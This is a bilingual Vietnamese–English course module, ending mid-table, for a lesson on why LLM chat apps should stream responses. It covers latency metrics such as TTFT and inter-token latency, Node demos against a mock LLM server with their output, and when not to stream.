/**
 * llm-apps — Chapter 3 — Streaming responses / Chương 3 — Phản hồi dạng streaming
 * Soạn: Gemini Neon (agy gemini-4-neon-high) theo scratchpad agy-a-llm-apps/BRIEF.md · máy đo kiem.mjs (output đối chiếu lần chạy thật, URL GET 200, link bài có thật, chống trùng DA-CO.md)
 * · soát kiến thức Gemini Carbon (agy gemini-4-carbon-high). Ghép bằng ghep.mjs 2026-12-06T06:34. GIỮ slug + title chương (seeder neo bằng chúng).
 */
export default {
  title: "Chapter 3 — Streaming responses|||Chương 3 — Phản hồi dạng streaming",
  description: "Trả lời từng phần theo thời gian thực, đúng cách người dùng mong đợi.",
  lessons: [
    {
      title: "3.1 — Why streaming matters for UX|||3.1 — Vì sao streaming quan trọng cho trải nghiệm",
      slug: "llm-3-1-vi-sao-streaming",
      type: "LESSON",
      isFreePreview: true,
      description: "Hiểu tâm lý chờ 8 giây màn hình trắng và bão bấm gửi lại, đo đủ 4 chỉ số trải nghiệm streaming (TTFT, ITL, tốc độ chảy, Total) để bắt stream giả, chọn đúng lúc không nên stream (việc chạy nền, JSON máy đọc) và bảo vệ kết nối streaming trên Node/Express.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 3 · Lesson 3.1 · Streaming responses</span>
<h2>Why waiting 8 seconds on a blank screen breaks UX — and when streaming actually belongs in your architecture</h2>
<p class="lead">By the end of Chapter 2 (<a href="/courses/llm-apps/learn?lessonSlug=llm-2-4-do-luong-prompt">Lesson 2.4</a>), your <strong>LabFlow Assistant</strong> had a sharp, versioned, regression-tested prompt. Yet even a spotless prompt feels broken if a student clicks "Send" and stares at a frozen spinner for eight seconds. In this opening lesson of Chapter 3, you will understand <strong>why</strong> streaming transforms perceived latency and prevents costly retry storms, measure all four streaming UX metrics (<strong>TTFT</strong>, <strong>ITL</strong>, <strong>delivery rate</strong>, and <strong>Total Latency</strong>) across both OpenAI and Anthropic SDKs, learn the exact decision rules for <strong>when NOT to stream</strong> (background jobs, strict JSON pipelines, safety pre-checks), inspect the security risks unique to open streams, and build a three-lane delivery router plus concurrency guard in Node.js.</p>

<h3>1. Waiting 8 seconds on a blank screen vs. live text: UX psychology and the retry storm</h3>
<p>In a traditional REST API — fetching a student profile or listing lab rooms from PostgreSQL — the server finishes in tens of milliseconds. Users barely notice the pause. An LLM works completely differently: it generates output <strong>token by token</strong> (sequentially, one small piece of text after another). Writing a 250-word Vietnamese explanation about room rules and ESP32 borrowing procedures can easily take 6 to 10 seconds from start to finish.</p>
<p>Think of ordering coffee at a busy cafe. If the barista looks at you right away, calls out your order, and you watch the espresso pouring into the cup, waiting a minute feels relaxed and trustworthy. Now imagine handing over cash, watching the barista walk behind a closed wall without a word, and standing in front of an empty counter for the exact same minute. Nothing changed on the stopwatch — yet your brain immediately starts wondering: <em>"Did they forget me? Should I order again?"</em></p>
<p>Streaming is the software equivalent of making the coffee in front of the customer. Instead of holding the entire answer on your backend until the model finishes the very last period, your backend forwards each chunk of text the moment the LLM produces it — just like seeing a friend's chat message type out live instead of waiting for a sealed paper letter.</p>

<h4>What if you ship a chat feature without streaming?</h4>
<ul>
  <li><strong>The retry storm (users multiply your API bill):</strong> Imagine presenting <strong>LabFlow Assistant</strong> during your SWP391 review. A student asks for a comparison of rooms B201 and B204 plus the ESP32 borrowing checklist. Your backend omits streaming and holds the HTTP request open for 8 seconds. After 3 silent seconds, the student thinks their campus Wi-Fi dropped and clicks "Send" twice more — or hits Refresh. Now your backend fires <strong>three identical LLM calls in parallel</strong>, tripling your token bill and hammering your provider's rate limit for one single question.</li>
  <li><strong>Perceived freeze and feature abandonment:</strong> Users do not measure wall-clock milliseconds; they measure <em>unexplained silence</em>. Once a chat box feels unresponsive, students stop trusting it and fall back to pinging the lab manager directly.</li>
  <li><strong>Hard infrastructure timeouts (HTTP 524):</strong> On a real production stack like <strong>cuongthai.com</strong> (Cloudflare → nginx → Docker on a 6 GB VPS), Cloudflare cuts silent HTTP requests that take longer than roughly <strong>100–125 seconds</strong> with HTTP <code>524</code>. If a complex explanation or slow reasoning model sits in a single buffered HTTP request without streaming bytes (or without moving to a background job), the edge proxy tears down the connection before a single character reaches the browser.</li>
</ul>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/api-design/learn?lessonSlug=api-10-3-realtime">API &amp; System Design 10.4 — Real-time APIs: polling, SSE or WebSocket</a>: how Server-Sent Events (SSE) keep a single one-way HTTP stream open to push events from server to client without polling overhead. In this lesson we go deeper into what is unique to LLMs: UX psychology of token-by-token generation, streaming latency metrics, when streaming is the wrong choice, and how to defend open streaming connections.</p></div>

<p>Compare the user's timeline across the exact same generation time:</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Without stream</span><span class="lz-t">0s → 8s Blank Screen</span><span class="lz-d">Backend waits for all tokens to finish. At second 3, the user assumes the app froze, clicks Send again, and spawns duplicate LLM calls. At second 8, a sudden wall of text slams onto the screen.</span></div>
  <div class="lz-step"><span class="lz-k">With streaming</span><span class="lz-t">~0.3s First Words</span><span class="lz-d">First words appear almost immediately. The user immediately knows the system received the question and starts reading the opening sentence while the model writes sentence two.</span></div>
  <div class="lz-step"><span class="lz-k">Mid-answer</span><span class="lz-t">Early Stop Option</span><span class="lz-d">If the user sees by sentence two that they asked the wrong room number, they can click Stop right away (Lesson 3.4) instead of waiting 8 seconds for an answer they do not want.</span></div>
  <div class="lz-step"><span class="lz-k">Finish</span><span class="lz-t">Same Wall-Clock, Faster Feel</span><span class="lz-d">Streaming does <em>not</em> make the LLM generate faster — total time is nearly identical — yet the user finishes reading almost as soon as the final token arrives.</span></div>
</div>

<h4>Demo 1 — Watch a silent buffered response trigger a 3x retry storm vs. live streaming</h4>
<p><em>Note on all demos in this lesson:</em> every LLM call below runs locally against our deterministic <strong>mock LLM server</strong> (<code>cong-cu/llm-gia.mjs</code>) using the official <code>openai</code> (v5.23.2) and <code>@anthropic-ai/sdk</code> (v1.15.0) SDKs on Node 22+. Real model phrasing, tokenizers (Vietnamese diacritics typically consume more tokens than the mock server's <code>chars / 4</code> estimate), and provider latencies will differ, while the request/response/stream protocol and measurement logic are real — on your own machine, point <code>baseURL</code> to your provider and load a real key from <code>process.env</code>. All millisecond readings below come from one real run on the authoring machine (macOS arm64, Node v26.8.1); your machine will measure slightly different numbers. (If you prefer <code>.ts</code> files, Node runs erasable TypeScript natively from Node 22.18 / 23.6; older Node 22 builds need <code>--experimental-strip-types</code>.)</p>
<p>To finish cleanly in ~2 seconds locally, Demo 1 scales a real ~10-second answer down by 10x (<code>treDauMs: 90</code>, <code>treMs: 16</code>, user patience threshold <code>300 ms</code> representing ~3 silent seconds in real life). Note an implementation detail in <code>callSingleAttempt</code>: on a real provider API, non-streaming passes <code>stream: false</code> and still waits until the GPU finishes generating every token before returning one JSON object; here, because our mock server only simulates per-token decode delay when <code>stream: true</code>, the <code>buffered</code> branch holds all chunks on the backend until completion to reproduce the exact blank-screen wait. Notice how the exact same answer and exact same total generation time produce wildly different request counts and token bills:</p>
<pre><code class="language-javascript">// chay/llm-3-1-vi-sao-streaming/01-tam-ly-cho-va-bao-retry.mjs
// Demo 1: Compare Blank-Screen wait (buffered) vs Real Streaming under an impatient user
// who clicks "Send" again whenever no text appears within the patience threshold.
import OpenAI from 'openai';
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const timer = setTimeout(() =&gt; process.exit(1), 15000);
timer.unref();

const LABFLOW_REPLY =
  'Phòng B201 chứa tối đa 30 sinh viên và có 15 bộ kit ESP32 cơ bản, còn B204 chứa tối đa 45 sinh viên kèm máy hiện sóng. Để mượn thiết bị cho đồ án SWP391, trưởng nhóm chọn danh sách linh kiện trên LabFlow và gửi giảng viên duyệt trước 24 giờ.';

// Scaled-down local timing (10x faster than a real ~8s generation so the demo finishes in ~2s):
//   treDauMs: 90 ms (represents ~0.9s TTFT), treMs: 16 ms x ~50 chunks (~800ms decode -&gt; ~8s real)
const srv = await batLlmGia({
  port: 18921,
  kichBan: {
    treDauMs: 90,
    treMs: 16,
    traLoi: () =&gt; LABFLOW_REPLY,
  },
});

const oa = new OpenAI({
  baseURL: srv.baseURLOpenAI,
  apiKey: 'sk-demo',
  maxRetries: 0,
});

// Patience threshold in scaled-down demo time (300 ms here ~= 3 seconds of silent screen in production)
const USER_PATIENCE_MS = 300;
const MAX_RETRY_CLICKS = 2; // impatient user taps "Send" up to 2 extra times

async function callSingleAttempt(mode, onFirstVisible) {
  const t0 = performance.now();
  let firstVisibleMs = null;
  let fullText = '';
  let usage = null;

  // On a real provider API, non-streaming uses &#96;stream: false&#96; and still waits until the GPU finishes all tokens.
  // Here our mock server only simulates per-token decode delay when &#96;stream: true&#96;, so the 'buffered' branch
  // holds all chunks on the backend until completion to reproduce the exact blank-screen wait.
  const stream = await oa.chat.completions.create({
    model: 'MODEL_TOT',
    stream: true,
    stream_options: { include_usage: true },
    messages: [
      { role: 'system', content: 'Bạn là Trợ lý LabFlow. Trả lời rõ ràng bằng tiếng Việt.' },
      { role: 'user', content: 'So sánh phòng B201 và B204, và cách mượn kit ESP32 cho SWP391?' },
    ],
  });

  for await (const chunk of stream) {
    const delta = chunk.choices[0]?.delta?.content ?? '';
    if (delta) {
      fullText += delta;
      // In streaming mode, user sees the very first delta immediately.
      // In buffered mode, backend holds everything until the loop finishes.
      if (mode === 'stream' &amp;&amp; firstVisibleMs === null) {
        firstVisibleMs = performance.now() - t0;
        onFirstVisible?.();
      }
    }
    if (chunk.usage) usage = chunk.usage;
  }

  const totalMs = performance.now() - t0;
  if (mode === 'buffered' || firstVisibleMs === null) {
    firstVisibleMs = totalMs;
    onFirstVisible?.();
  }

  return {
    firstVisibleMs: Math.round(firstVisibleMs ?? totalMs),
    totalMs: Math.round(totalMs),
    chars: fullText.length,
    promptTokens: usage?.prompt_tokens ?? 0,
    completionTokens: usage?.completion_tokens ?? 0,
  };
}

async function simulateUserSession(mode) {
  const startCount = srv.nhatKy.length;
  const activeCalls = [];
  let userSawFirstText = false;
  let extraClicks = 0;

  // Attempt #1 — flip userSawFirstText the moment the first visible text reaches the screen
  const firstPromise = callSingleAttempt(mode, () =&gt; {
    userSawFirstText = true;
  });
  activeCalls.push(firstPromise);

  // Same impatient-user loop for BOTH modes: every USER_PATIENCE_MS with nothing on screen, user hits Send again
  for (let i = 0; i &lt; MAX_RETRY_CLICKS; i++) {
    await new Promise((r) =&gt; setTimeout(r, USER_PATIENCE_MS));
    if (!userSawFirstText) {
      extraClicks++;
      activeCalls.push(callSingleAttempt(mode));
    }
  }

  const results = await Promise.all(activeCalls);
  const requestsSent = srv.nhatKy.length - startCount;
  const billedIn = results.reduce((sum, r) =&gt; sum + r.promptTokens, 0);
  const billedOut = results.reduce((sum, r) =&gt; sum + r.completionTokens, 0);

  return {
    mode,
    firstVisibleMs: results[0].firstVisibleMs,
    totalMs: results[0].totalMs,
    extraClicks,
    requestsSent,
    billedIn,
    billedOut,
    totalTokens: billedIn + billedOut,
  };
}

try {
  const buffered = await simulateUserSession('buffered');
  const streamed = await simulateUserSession('stream');

  console.log('=== MO PHONG TAM LY NGUOI DUNG (NGUONG KIEN NHAN = 300ms TRONG DEMO) ===');
  for (const r of [buffered, streamed]) {
    console.log(
      &#96;&#36;{r.mode.padEnd(9)} | FirstText: &#36;{String(r.firstVisibleMs).padStart(4)} ms | Total: &#36;{String(r.totalMs).padStart(4)} ms | BamGuiLai: &#36;{r.extraClicks} | Requests: &#36;{r.requestsSent} | TotalTokens(est): &#36;{r.totalTokens}&#96;
    );
  }
  const ratio = (buffered.totalTokens / streamed.totalTokens).toFixed(1);
  console.log(
    &#96;&#92;nKet luan: Cung 1 cau tra loi (&#36;{LABFLOW_REPLY.length} ky tu), khong stream khien nguoi dung cho &#36;{buffered.firstVisibleMs} ms man hinh trang, bam gui lai &#36;{buffered.extraClicks} lan -&gt; ton gap &#36;{ratio}x token so voi streaming (&#36;{streamed.firstVisibleMs} ms da thay chu dau tien).&#96;
  );
} finally {
  await srv.dong();
}</code></pre>
<div class="out">=== MO PHONG TAM LY NGUOI DUNG (NGUONG KIEN NHAN = 300ms TRONG DEMO) ===
buffered  | FirstText: 1022 ms | Total: 1022 ms | BamGuiLai: 2 | Requests: 3 | TotalTokens(est): 315
stream    | FirstText:  103 ms | Total: 1055 ms | BamGuiLai: 0 | Requests: 1 | TotalTokens(est): 105

Ket luan: Cung 1 cau tra loi (241 ky tu), khong stream khien nguoi dung cho 1022 ms man hinh trang, bam gui lai 2 lan -&gt; ton gap 3.0x token so voi streaming (103 ms da thay chu dau tien).</div>

<p>Read those two lines carefully. Notice that total generation time is practically identical (<code>1022 ms</code> vs <code>1055 ms</code>) — streaming did not magically speed up the GPU. Yet because the buffered version left the user staring at a blank screen past the <code>300 ms</code> patience mark, the impatient user triggered <code>2</code> duplicate retries, turning <code>1</code> request (<code>105</code> estimated tokens) into <code>3</code> requests (<code>315</code> tokens — <strong>3.0x the cost</strong>). Meanwhile, streaming delivered the first visible words at <code>103 ms</code>, calming the user immediately with zero duplicate calls.</p>

<h3>2. Time-to-First-Token (TTFT) and the four metrics users actually feel</h3>
<p>In <a href="/courses/llm-apps/learn?lessonSlug=llm-0-2-chon-model">Lesson 0.2</a>, you met <strong>Time-to-First-Token (TTFT)</strong> for choosing between model tiers. When you engineer a streaming feature, however, you need the full four-metric instrument panel because TTFT alone can still hide stuttering playback or proxy buffering:</p>
<ol>
  <li><strong>TTFT — Time-to-First-Token:</strong> elapsed time from sending the request until the <em>first visible text chunk</em> appears on screen. This is the single most important UX metric for interactive apps because it determines whether the app feels alive or dead.</li>
  <li><strong>ITL / TPOT — Inter-Token Latency (or Time Per Output Token):</strong> the gap between consecutive chunks after the first token arrives. Humans read comfortably when chunks arrive at a steady rhythm. If ITL has wild spikes (high <code>p95</code> or <code>max</code> — called <strong>jitter</strong>), text freezes for 1.5 seconds and then jumps two lines, making the UI feel broken even if TTFT was low.</li>
  <li><strong>Delivery Rate / Throughput (tokens or chunks per second):</strong> how fast output flows during decoding. Too slow feels painfully sluggish; an absurdly high burst rate (hundreds of chunks per second) is a telltale sign of a <strong>fake buffered stream</strong> dumping everything at once!</li>
  <li><strong>Total Latency (End-to-End Latency):</strong> wall-clock time until the final stop event. Critical for machine-read pipelines (which cannot run until the whole JSON arrives), secondary for human chat as long as TTFT and ITL stay smooth.</li>
</ol>

<h4>Why does TTFT suddenly spike?</h4>
<p>Before an LLM can emit even the very first output token, it must execute the <strong>prefill</strong> phase: reading and processing <em>every single input token</em> you sent (system prompt + conversation history + few-shot examples + tool definitions). A bloated 6,000-token prompt forces much heavier prefill work than a lean 300-token prompt. On top of prefill, <strong>reasoning models</strong> spend additional seconds generating hidden internal thinking tokens before emitting the first visible text token — so your UI sees a longer pause before visible prose starts. Finally, network hops, reverse-proxy buffers, and provider queue congestion all add directly to TTFT.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/api-design/learn?lessonSlug=api-8-1-so-lieu">API &amp; System Design 8.1 — Latency budgets</a> and <a href="/courses/nginx/learn?lessonSlug=nginx-3-4-timeout">Nginx 3.4 — Timeouts and the lying 200</a>: where network round-trips, TLS handshakes, and nginx proxy timeouts spend milliseconds in standard HTTP requests. Below we map the LLM-specific layers — prefill, thinking pauses, ITL jitter, and proxy buffering — across every hop from the user's browser to the provider GPU.</p></div>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">1. Browser UI</span><span class="lz-v">Sends <code>POST /api/chat</code>, displays an immediate status indicator ("Connecting..."), and renders incremental chunks safely without freezing layout.</span></div>
  <div class="lz-layer"><span class="lz-k">2. Cloudflare Edge</span><span class="lz-v">DNS + CDN proxy. Cuts silent stalled HTTP requests after ~100–125 seconds (HTTP <code>524</code>); streaming keeps bytes flowing so long replies stay alive.</span></div>
  <div class="lz-layer"><span class="lz-k">3. Nginx Reverse Proxy</span><span class="lz-v">Default <code>proxy_buffering on</code> or gzip compression can silently trap small SSE chunks until a buffer fills — turning real streaming into a fake burst unless disabled (Lesson 3.3).</span></div>
  <div class="lz-layer"><span class="lz-k">4. Node / FastAPI Backend</span><span class="lz-v">Authenticates user, enforces rate/concurrency limits, forwards LLM chunks immediately without accumulating the whole string, and propagates client disconnects upstream.</span></div>
  <div class="lz-layer"><span class="lz-k">5. LLM Provider (GPU)</span><span class="lz-v">Queue wait → <strong>Prefill</strong> (reads entire input prompt) → optional hidden <strong>Reasoning</strong> → <strong>Token #1 (TTFT)</strong> → sequential <strong>Decode</strong> (ITL / throughput) → terminal event + <code>usage</code>.</span></div>
</div>

<div class="note-ct"><strong>Real production experience on cuongthai.com:</strong>
  <ul>
    <li><strong>"Fake streaming" gateways exist in the wild:</strong> While testing LLM gateways behind cuongthai.com, one gateway delivered over a hundred SSE chunks inside the <em>same millisecond</em>. Every header looked like valid SSE, yet the user still stared at a blank screen until the very end.</li>
    <li><strong>Check concurrent load before blaming the model:</strong> An error <code>Upstream stream ended without a terminal response event</code> was nearly documented as "this model breaks during streaming." Re-running when no other test script was hammering the gateway simultaneously succeeded cleanly — overlapping load had saturated the upstream connection.</li>
  </ul>
</div>

<h4>Demo 2 — Measure TTFT, ITL (avg/p95), Delivery Rate, Total, and Spread on both OpenAI and Anthropic SDKs</h4>
<p>Run <code>chay/llm-3-1-vi-sao-streaming/02-do-4-chi-so-ttft-itl-jitter.mjs</code> to compare three profiles using both official SDKs: (A) a lean prompt with smooth streaming, (B) a heavy prefill / thinking pause followed by smooth decoding, and (C) a buffered "fake stream" gateway:</p>
<pre><code class="language-javascript">// chay/llm-3-1-vi-sao-streaming/02-do-4-chi-so-ttft-itl-jitter.mjs
// Demo 2: Measure all 4 streaming UX metrics (TTFT, ITL avg/p95/max, Throughput, Total)
// across OpenAI SDK and Anthropic SDK to distinguish smooth streaming, heavy prefill, and fake streaming.
import OpenAI from 'openai';
import Anthropic from '@anthropic-ai/sdk';
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const timer = setTimeout(() =&gt; process.exit(1), 15000);
timer.unref();

const ANSWER =
  'Quy trình đặt phòng lab trên LabFlow gồm 4 bước: chọn phòng phù hợp sức chứa, chọn khung giờ trong khoảng 07:30 đến 21:00, nhập mã lớp học phần cùng danh sách thiết bị cần mượn, và theo dõi trạng thái duyệt từ giảng viên.';

// 3 realistic server profiles
const srvSmooth = await batLlmGia({
  port: 18922,
  kichBan: { treDauMs: 70, treMs: 18, traLoi: () =&gt; ANSWER },
});
const srvHeavyPrefill = await batLlmGia({
  port: 18923,
  kichBan: { treDauMs: 420, treMs: 18, traLoi: () =&gt; ANSWER }, // long history or hidden reasoning pause
});
const srvFakeBuffered = await batLlmGia({
  port: 18924,
  kichBan: { treDauMs: 520, treMs: 0, traLoi: () =&gt; ANSWER }, // gateway buffers then dumps everything
});

function percentile(sorted, p) {
  if (sorted.length === 0) return 0;
  const idx = Math.min(sorted.length - 1, Math.ceil((p / 100) * sorted.length) - 1);
  return sorted[idx];
}

function summarizeMetrics(label, sdkName, t0, arrivalTimes, chars) {
  const totalMs = performance.now() - t0;
  const ttftMs = arrivalTimes.length ? arrivalTimes[0] - t0 : totalMs;
  const gaps = [];
  for (let i = 1; i &lt; arrivalTimes.length; i++) {
    gaps.push(arrivalTimes[i] - arrivalTimes[i - 1]);
  }
  const sortedGaps = [...gaps].sort((a, b) =&gt; a - b);
  const avgItl = gaps.length ? gaps.reduce((s, x) =&gt; s + x, 0) / gaps.length : 0;
  const p95Itl = percentile(sortedGaps, 95);
  const maxItl = sortedGaps.length ? sortedGaps.at(-1) : 0;
  const spreadMs = arrivalTimes.length &gt; 1 ? arrivalTimes.at(-1) - arrivalTimes[0] : 0;
  const spreadPct = totalMs &gt; 0 ? Math.round((spreadMs / totalMs) * 100) : 0;
  const chunksPerSec =
    spreadMs &gt; 0
      ? (arrivalTimes.length - 1) / (spreadMs / 1000)
      : totalMs &gt; 0
        ? arrivalTimes.length / (totalMs / 1000)
        : 0;

  let verdict = 'SMOOTH_UX';
  if (arrivalTimes.length &gt;= 10 &amp;&amp; (spreadPct &lt; 15 || avgItl &lt; 3)) {
    verdict = 'FAKE_OR_BUFFERED_STREAM';
  } else if (ttftMs &gt; 300) {
    verdict = 'HIGH_TTFT_PREFILL_OR_THINKING';
  }

  return {
    label,
    sdkName,
    ttftMs: Math.round(ttftMs),
    avgItl: Number(avgItl.toFixed(1)),
    p95Itl: Number(p95Itl.toFixed(1)),
    maxItl: Number(maxItl.toFixed(1)),
    chunksPerSec: Number(chunksPerSec.toFixed(1)),
    totalMs: Math.round(totalMs),
    spreadPct,
    chunks: arrivalTimes.length,
    chars,
    verdict,
  };
}

async function measureOpenAI(label, baseURL) {
  const oa = new OpenAI({ baseURL, apiKey: 'sk-demo', maxRetries: 0 });
  const t0 = performance.now();
  const times = [];
  let chars = 0;

  const stream = await oa.chat.completions.create({
    model: 'MODEL_TOT',
    stream: true,
    messages: [{ role: 'user', content: 'Hướng dẫn quy trình đặt phòng LabFlow?' }],
  });
  for await (const chunk of stream) {
    const delta = chunk.choices[0]?.delta?.content ?? '';
    if (delta) {
      times.push(performance.now());
      chars += delta.length;
    }
  }
  return summarizeMetrics(label, 'OpenAI', t0, times, chars);
}

async function measureAnthropic(label, baseURL) {
  const an = new Anthropic({ baseURL, apiKey: 'sk-demo', maxRetries: 0 });
  const t0 = performance.now();
  const times = [];
  let chars = 0;

  const stream = an.messages.stream({
    model: 'MODEL_TOT',
    max_tokens: 200,
    messages: [{ role: 'user', content: 'Hướng dẫn quy trình đặt phòng LabFlow?' }],
  });
  stream.on('text', (delta) =&gt; {
    if (delta) {
      times.push(performance.now());
      chars += delta.length;
    }
  });
  await stream.finalMessage();
  return summarizeMetrics(label, 'Anthropic', t0, times, chars);
}

try {
  const rows = [
    await measureOpenAI('A. Short prompt (OpenAI)', srvSmooth.baseURLOpenAI),
    await measureAnthropic('A. Short prompt (Anthropic)', srvSmooth.baseURLAnthropic),
    await measureOpenAI('B. Heavy prefill / thinking', srvHeavyPrefill.baseURLOpenAI),
    await measureAnthropic('C. Fake buffered gateway', srvFakeBuffered.baseURLAnthropic),
  ];

  console.log('=== BANG DO 4 CHI SO TRAI NGHIEM STREAMING (MOT LAN CHAY TREN MAY SOAN) ===');
  for (const r of rows) {
    console.log(
      &#96;&#36;{r.label.padEnd(28)} | TTFT:&#36;{String(r.ttftMs).padStart(4)}ms | ITL avg/p95:&#36;{String(r.avgItl).padStart(4)}/&#36;{String(r.p95Itl).padStart(4)}ms | Rate:&#36;{String(r.chunksPerSec).padStart(5)} ch/s | Total:&#36;{String(r.totalMs).padStart(4)}ms | Spread:&#36;{String(r.spreadPct).padStart(2)}% | &#36;{r.verdict}&#96;
    );
  }
  console.log(
    &#96;&#92;nGhi chu: Profile C co Total (&#36;{rows[3].totalMs}ms) NGAN HON Profile A (&#36;{rows[0].totalMs}ms) va B (&#36;{rows[2].totalMs}ms), nhung Spread chi &#36;{rows[3].spreadPct}% va ITL trung binh &#36;{rows[3].avgItl}ms -&gt; nguoi dung van nhin man hinh trang den tan luc don cuc.&#96;
  );
} finally {
  await Promise.all([srvSmooth.dong(), srvHeavyPrefill.dong(), srvFakeBuffered.dong()]);
}</code></pre>
<div class="out">=== BANG DO 4 CHI SO TRAI NGHIEM STREAMING (MOT LAN CHAY TREN MAY SOAN) ===
A. Short prompt (OpenAI)     | TTFT:  87ms | ITL avg/p95:20.1/21.8ms | Rate: 49.8 ch/s | Total: 996ms | Spread:89% | SMOOTH_UX
A. Short prompt (Anthropic)  | TTFT:  84ms | ITL avg/p95:19.4/20.4ms | Rate: 51.5 ch/s | Total: 959ms | Spread:89% | SMOOTH_UX
B. Heavy prefill / thinking  | TTFT: 425ms | ITL avg/p95:19.7/23.6ms | Rate: 50.7 ch/s | Total:1312ms | Spread:66% | HIGH_TTFT_PREFILL_OR_THINKING
C. Fake buffered gateway     | TTFT: 532ms | ITL avg/p95: 1.7/ 5.5ms | Rate:575.3 ch/s | Total: 609ms | Spread:13% | FAKE_OR_BUFFERED_STREAM

Ghi chu: Profile C co Total (609ms) NGAN HON Profile A (996ms) va B (1312ms), nhung Spread chi 13% va ITL trung binh 1.7ms -&gt; nguoi dung van nhin man hinh trang den tan luc don cuc.</div>

<p>Look closely at Profile B vs. Profile C — this is the exact distinction senior engineers look for in production metrics:</p>
<ul>
  <li><strong>Profile A (OpenAI &amp; Anthropic):</strong> TTFT is <code>84–87 ms</code>, ITL is steady (<code>19.4–21.8 ms</code> with tight <code>p95</code>, delivery rate <code>49.8–51.5 ch/s</code>), and text spreads smoothly across <code>89%</code> of total duration. Both SDKs deliver identical UX when properly unbuffered.</li>
  <li><strong>Profile B (Heavy prefill / reasoning pause):</strong> Decoding is still smooth (<code>ITL p95: 23.6 ms</code>, <code>Rate: 50.7 ch/s</code>, <code>Spread: 66%</code>), but TTFT jumped nearly 5x to <code>425 ms</code>. Fix this by trimming unbounded conversation history (<a href="/courses/llm-apps/learn?lessonSlug=llm-1-1-cau-truc-message">Lesson 1.1</a>), using prompt caching where providers support it, or displaying a live status phase (<em>"Checking room rules..."</em>) during reasoning pauses.</li>
  <li><strong>Profile C (Fake buffered stream):</strong> Total time is the <em>shortest</em> of all (<code>609 ms</code>!), yet TTFT is <code>532 ms</code>, <code>Spread</code> collapses to <code>13%</code>, and the delivery rate explodes to an inhuman <code>575.3 ch/s</code> (average gap <code>1.7 ms</code>). That signature instantly exposes buffering at an upstream gateway or nginx layer.</li>
</ul>

<div class="pitfall co-tieu-de"><p><strong>Trap — Judging UX by Total Latency or trusting HTTP headers without measuring chunk spread.</strong> A route returning <code>Content-Type: text/event-stream</code> can still deliver a dead-blank-screen UX if nginx buffers small writes, Express applies gzip compression without flushing, or an upstream gateway accumulates the entire reply before bursting chunks in 1 ms. Always verify TTFT, ITL p95, and <code>Spread (%)</code> directly from a client outside localhost.</p></div>

<h3>3. When you should NOT stream — and when streaming actually hurts</h3>
<p>After seeing how dramatically streaming improves chat UX, many developers swing to the opposite extreme and set <code>stream: true</code> on <em>every single LLM call in the codebase</em>. That creates unnecessary complexity, harder error handling, and real bugs.</p>
<p>Think of the difference between a <strong>tour guide</strong> and a <strong>tax invoice</strong>. A human visitor loves hearing a tour guide speak sentence by sentence (streaming). An accounting scanner cannot book half a tax invoice into PostgreSQL — it needs the complete, sealed, validated document before touching the database (non-streaming).</p>
<p>Skip streaming — or keep streaming internal rather than pushing directly to the user — in these five situations:</p>
<ol>
  <li><strong>Background and scheduled jobs:</strong> Nightly IoT sensor summaries at 02:00, batch tagging of 500 student feedback tickets, or a morning digest cron job (like cuongthai.com's morning auto-generated digest, which is deliberately kept <strong>OFF by default</strong> so a forgotten flag never burns daily tokens silently). Nobody is staring at a screen watching characters appear; run non-streaming inside a background worker and return <code>202 Accepted</code> with a <code>jobId</code> (you will study queues and workers deeply in <a href="/courses/background-jobs">Queues &amp; Background Jobs</a>).</li>
  <li><strong>Machine-read structured JSON pipelines:</strong> Extracting <code>{"roomCode":"B201","date":"2026-12-05","seats":25}</code> to feed into Zod/Pydantic and Prisma (<a href="/courses/llm-apps/learn?lessonSlug=llm-4-2-json-schema">Lesson 4.2</a>). Half a JSON string (<code>{"roomCode":"B2</code>) cannot pass <code>JSON.parse()</code> or schema validation. Streaming only adds parser overhead without helping the database insert run any sooner.</li>
  <li><strong>Ultra-short classification and routing calls:</strong> Returning a 1-to-10-token label like <code>BOOKING</code>, <code>POLICY</code>, or <code>SPAM</code> using <code>MODEL_RE</code> finishes almost instantaneously. Plain request/response JSON is simpler to retry, log, and test.</li>
  <li><strong>Mandatory pre-display safety or legal compliance checks:</strong> If your application must inspect the <em>entire</em> generated reply for leaked PII, banned HTML, or factual/policy violations before a single word reaches the customer, raw word-by-word streaming is dangerous: once an inaccurate promise appears on screen, retracting it is too late. Recall <strong>Moffatt v. Air Canada</strong> (Civil Resolution Tribunal, British Columbia, February 2024): the airline was held liable for inaccurate bereavement fare guidance generated by its support chatbot. In high-stakes domains, validate tool/policy facts first (or buffer a verification pass) before displaying prose.</li>
  <li><strong>Exact response caching (Redis / CDN):</strong> Caching a complete JSON payload in Redis for repeated FAQ questions (<em>"What time does lab B201 close?"</em>) is straightforward in non-streaming mode. Caching a live stream requires capturing chunks on the side, handling aborted streams so you never cache a half-finished answer, and replaying cached text cleanly.</li>
</ol>

<table>
  <thead>
    <tr>
      <th>Feature in LabFlow / Product</th>
      <th>Primary Reader</th>
      <th>Typical Output Length</th>
      <th>Needs Full Pre-Check?</th>
      <th>Recommended Mode</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Student Q&amp;A chat (<code>interactive_chat</code>)</td>
      <td>Human reading live</td>
      <td>Medium–Long (100–500 tokens)</td>
      <td>Incremental XSS filter on UI</td>
      <td><strong>Stream (SSE)</strong></td>
    </tr>
    <tr>
      <td>Intent router (<code>classify_intent</code>)</td>
      <td>Backend code</td>
      <td>Tiny (5–20 tokens JSON)</td>
      <td>Zod schema validation</td>
      <td><strong>Sync Non-stream</strong></td>
    </tr>
    <tr>
      <td>Booking form extraction (<code>extract_booking</code>)</td>
      <td>Backend + PostgreSQL</td>
      <td>Short (30–80 tokens JSON)</td>
      <td><code>JSON.parse</code> + Zod + DB check</td>
      <td><strong>Sync Non-stream</strong></td>
    </tr>
    <tr>
      <td>Nightly IoT log summary (<code>nightly_iot_digest</code>)</td>
      <td>Saved report / morning email</td>
      <td>Long (400–1,500 tokens)</td>
      <td>Yes, before saving/emailing</td>
      <td><strong>Background Job (Non-stream)</strong></td>
    </tr>
    <tr>
      <td>Long multi-document audit (&gt; 30s)</td>
      <td>Human reading later</td>
      <td>Very long / multi-step</td>
      <td>Yes (avoids Cloudflare 524)</td>
